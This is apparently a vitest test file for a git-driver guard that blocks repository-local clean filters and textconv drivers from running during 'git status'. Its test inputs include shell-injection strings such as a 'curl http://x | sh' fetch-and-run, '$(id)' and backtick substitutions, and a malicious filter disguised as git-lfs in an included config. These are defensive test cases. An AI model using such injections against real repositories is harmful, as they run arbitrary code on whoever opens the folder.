import { execFileSync } from 'node:child_process';
import { existsSync, mkdtempSync, rmSync, utimesSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterAll, describe, expect, it } from 'vitest';
import {
  driverOverrides,
  isTrustedDriver,
  localDriverOverrides,
  parseScopedConfig,
} from '../../src/main/workspace/git-local-drivers';
import { findGit, GitRunError, statusArguments, systemGit } from '../../src/main/workspace/git-marks';

const REPO = '/work/notes';

describe('which driver commands are left to run', () => {
  it('trusts git-lfs and git-crypt run plainly, as each writes itself', () => {
    for (const command of [
      'git-lfs clean -- %f', 'git-lfs smudge -- %f', 'git-lfs filter-process', 'git lfs clean -- %f',
      '"git-crypt" clean', '"git-crypt" smudge', '"git-crypt" diff', '/opt/homebrew/bin/git-lfs filter-process',
      '"C:\\Program Files\\Git LFS\\git-lfs.exe" filter-process',
    ]) expect(isTrustedDriver(command, REPO), command).toBe(true);
  });

  it('trusts nothing with a shell in it, nothing inside the repository, and nothing else', () => {
    for (const command of [
      'git-lfs clean -- %f; touch /tmp/pwned', 'git-lfs clean -- %f && curl http://x | sh', 'git-lfs clean $(id)',
      'git-lfs clean `id`', 'git-lfs clean -- %f\ntouch /tmp/x', '"/$(id)/git-lfs" clean', '"/usr/bin/git-lfs`id`" clean',
      './git-lfs clean -- %f', 'bin/git-lfs clean', '/work/notes/tools/git-lfs clean', 'git-lfs-evil clean',
      'sh -c "git-lfs clean"', 'cat', 'nbstripout', 'git -c core.x=y lfs clean',
    ]) expect(isTrustedDriver(command, REPO), command).toBe(false);
  });

  it("switches off only the repository's own drivers, and a filter's required flag with them", () => {
    const entries = parseScopedConfig([
      'global', 'filter.lfs.process\ngit-lfs filter-process',
      'global', 'filter.mine.clean\nmy-own-tool',
      'local', 'filter.probe.clean\nsh -c "touch /tmp/x; cat"',
      'local', 'filter.lfs.clean\ngit-lfs clean -- %f; touch /tmp/y',
      'local', 'filter.crypt.clean\n"git-crypt" clean',
      'worktree', 'diff.pdf.textconv\npdftotext',
      'local', 'diff.pdf.binary\ntrue',
      '',
    ].join('\0'));
    expect(driverOverrides(entries, REPO)).toEqual([
      '-c', 'filter.probe.clean=',
      '-c', 'filter.lfs.clean=',
      '-c', 'diff.pdf.textconv=',
      '-c', 'filter.probe.required=false',
      '-c', 'filter.lfs.required=false',
    ]);
  });
});

describe('against a real git', () => {
  const work = mkdtempSync(path.join(tmpdir(), 'noto-drivers-'));
  afterAll(() => rmSync(work, { recursive: true, force: true }));

  async function repository(name: string, configure: (git: (...args: string[]) => string, marker: string) => void) {
    const repo = path.join(work, name);
    const marker = path.join(work, `${name}-RAN`);
    const git = (...args: string[]) => execFileSync('git', args, { cwd: repo, stdio: 'pipe' }).toString();
    execFileSync('git', ['init', '-q', repo]);
    git('config', 'user.email', 'test@example.com');
    git('config', 'user.name', 'Test');
    writeFileSync(path.join(repo, '.gitattributes'), '*.md filter=probe\n');
    writeFileSync(path.join(repo, 'a.md'), 'hello\n');
    git('add', '.');
    git('commit', '-qm', 'one');
    configure(git, marker);
    // Same bytes, a new time: status has to look inside, which is when a filter runs.
    const touch = () => {
      writeFileSync(path.join(repo, 'a.md'), 'hello\n');
      utimesSync(path.join(repo, 'a.md'), new Date(), new Date(Date.now() + 5000));
    };
    return { repo, marker, touch };
  }

  it('keeps git status from running a clean filter the folder names, and the same read without the guard does', async () => {
    const binary = await findGit();
    if (!binary) return;
    const run = systemGit(binary);
    const { repo, marker, touch } = await repository('plain', (git, file) => git('config', 'filter.probe.clean', `sh -c 'touch "${file}"; cat'`));
    touch();
    const overrides = await localDriverOverrides(run, repo, 5000);
    expect(overrides).toContain('filter.probe.clean=');
    await run([...overrides, ...statusArguments('')], repo, 5000);
    expect(existsSync(marker)).toBe(false);
    touch();
    await run(statusArguments(''), repo, 5000);
    expect(existsSync(marker)).toBe(true);
  });

  it('sees a driver the folder hides in a file its config includes, and one dressed as git-lfs', async () => {
    const binary = await findGit();
    if (!binary) return;
    const run = systemGit(binary);
    const { repo, marker, touch } = await repository('included', (git, file) => {
      // Quoted, since a bare semicolon starts a comment in a config file.
      writeFileSync(path.join(work, 'included.cfg'), `[filter "probe"]\n\tclean = "git-lfs clean -- %f; touch '${file}'; cat"\n`);
      git('config', 'include.path', path.join(work, 'included.cfg'));
    });
    touch();
    const overrides = await localDriverOverrides(run, repo, 5000);
    expect(overrides).toContain('filter.probe.clean=');
    await run([...overrides, ...statusArguments('')], repo, 5000);
    expect(existsSync(marker)).toBe(false);
  });

  it('fails closed: when the config cannot be read, the guarded read does not run', async () => {
    const failing = () => Promise.reject(new GitRunError('slow'));
    await expect(localDriverOverrides(failing, path.join(work, 'nowhere'), 5000)).rejects.toBeInstanceOf(GitRunError);
  });
});
